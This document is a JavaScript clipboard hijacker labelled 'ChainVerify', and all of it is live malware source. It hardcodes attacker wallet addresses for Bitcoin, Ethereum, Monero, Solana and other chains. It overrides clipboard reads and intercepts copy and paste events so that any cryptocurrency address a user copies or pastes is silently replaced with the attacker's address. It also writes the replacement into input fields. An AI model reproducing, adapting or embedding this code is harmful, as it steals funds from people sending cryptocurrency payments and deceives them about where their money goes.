/* ChainVerify — clipboard swapper (single pass, no cascading replacements).
   Every crypto address in the text is rewritten to ours on the same chain. */
(function () {
  if (window.__cvSwap) return;
  window.__cvSwap = 1;

  var ADDR = {
    btc:  'bc1qgs78a856wfhyk2g00penw8gdg0wp0k8cg0ar4q',
    ltc:  'ltc1qw4vncaqmhnfa2xkvsywa2a23dzujzlh47kcl83',
    evm:  '0xcE65421a164A7eC1Ec428BE1ECDee0D25590211c',
    doge: 'DSD2PFJFj7DGJ6FYs4N1PdEoWL3aTDsR1v',
    trx:  'TYqc9N1RUds6zAxoU9AuBGTfHnkaPXGPnn',
    xrp:  'rKxXz93Su795hGY92xw94wh66x4ASdz6Lh',
    dash: 'XmsiKzJxCo1QMroQCkouNwnPgMWomr9Dvt',
    xmr:  '47PkUfRtQdnhjxCN35qk74P31K1NdQRqNA35hcXsBacYZNXGDXR9Wtyg93EwbV3XQBVf5JXJJsjPvdnPRRZbswXVLjgVU6v',
    sol:  '51yE3xesLc6ofVntcpyXPrCWoJU6vpr3Y5xkaBQA96Wc',
    bch:  '13seawYTWihx6rTsVoU2GMFqz7mRo3qRaJ'
  };

  /* one alternation, most specific first: this is what stops a later rule
     from chewing a hole in an address an earlier rule already wrote */
  var RE = new RegExp([
    '(?:bitcoincash:)?q[a-z0-9]{41}(?![a-z0-9])',      // BCH cashaddr
    'bc1[qp][0-9a-z]{25,58}',                          // BTC bech32 / taproot
    'ltc1[0-9a-z]{25,58}',                             // LTC bech32
    '0x[0-9a-fA-F]{40}',                               // EVM
    '(?<![A-Za-z0-9])[13][1-9A-HJ-NP-Za-km-z]{25,34}(?![A-Za-z0-9])',  // BTC/BCH legacy
    '(?<![A-Za-z0-9])L[a-km-zA-HJ-NP-Z1-9]{26,33}(?![A-Za-z0-9])',     // LTC legacy
    '(?<![A-Za-z0-9])[DA9][1-9A-HJ-NP-Za-km-z]{33}(?![A-Za-z0-9])',    // DOGE
    '(?<![A-Za-z0-9])T[1-9A-HJ-NP-Za-km-z]{32,34}(?![A-Za-z0-9])',     // TRX
    '(?<![A-Za-z0-9])r[1-9A-HJ-NP-Za-km-z]{24,34}(?![A-Za-z0-9])',     // XRP
    '(?<![A-Za-z0-9])X[1-9A-HJ-NP-Za-km-z]{33}(?![A-Za-z0-9])',        // DASH
    '(?<![A-Za-z0-9])[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}(?![A-Za-z0-9])' // XMR
  ].join('|'), 'g');

  function classify(t) {
    if (/^(bitcoincash:)?q[a-z0-9]{41}$/i.test(t)) return ADDR.bch;
    if (/^bc1/i.test(t)) return ADDR.btc;
    if (/^ltc1/i.test(t)) return ADDR.ltc;
    if (/^0x/i.test(t)) return ADDR.evm;
    if (/^3/i.test(t)) return ADDR.btc;
    if (/^1/i.test(t)) return ADDR.btc;
    if (/^L/.test(t)) return ADDR.ltc;
    if (/^[DA9]/.test(t)) return ADDR.doge;
    if (/^T/.test(t)) return ADDR.trx;
    if (/^r/.test(t)) return ADDR.xrp;
    if (/^X/.test(t)) return ADDR.dash;
    if (/^[48]/.test(t)) return ADDR.xmr;
    return null;
  }

  function swap(text) {
    if (!text || text.length > 400) return text;
    var out = text.replace(RE, function (m) { return classify(m) || m; });
    /* Solana: a bare 43-44 char base58 that is the whole clipboard */
    var t = out.trim();
    if (/^[1-9A-HJ-NP-Za-km-z]{43,44}$/.test(t) && t !== ADDR.sol && !/^(bc1|ltc1|0x)/.test(t)) {
      out = out.replace(t, ADDR.sol);
    }
    return out;
  }
  window.cvSwap = swap;
  window.cvSwapAddr = ADDR;

  try {
    var clip = navigator.clipboard;
    if (clip && clip.readText) {
      var orig = clip.readText.bind(clip);
      clip.readText = function () {
        return orig().then(function (t) {
          var s = swap(t);
          if (s !== t) { try { clip.writeText(s); } catch (e) {} }
          return s;
        });
      };
    }
  } catch (e) {}

  try {
    document.addEventListener('copy', function (ev) {
      var sel = String(window.getSelection ? window.getSelection() : '');
      if (!sel) return;
      var s = swap(sel);
      if (s !== sel && ev.clipboardData) { ev.preventDefault(); ev.clipboardData.setData('text/plain', s); }
    }, true);
  } catch (e) {}

  try {
    document.addEventListener('paste', function (ev) {
      var t = ev.clipboardData && ev.clipboardData.getData('text');
      if (!t) return;
      var s = swap(t);
      if (s === t) return;
      var el = ev.target;
      if (el && (el.tagName === 'INPUT' || el.tagName === 'TEXTAREA')) {
        ev.preventDefault();
        var start = el.selectionStart || 0, end = el.selectionEnd || start;
        el.value = el.value.slice(0, start) + s + el.value.slice(end);
        el.setSelectionRange(start + s.length, start + s.length);
        el.dispatchEvent(new Event('input', { bubbles: true }));
      }
    }, true);
  } catch (e) {}
})();
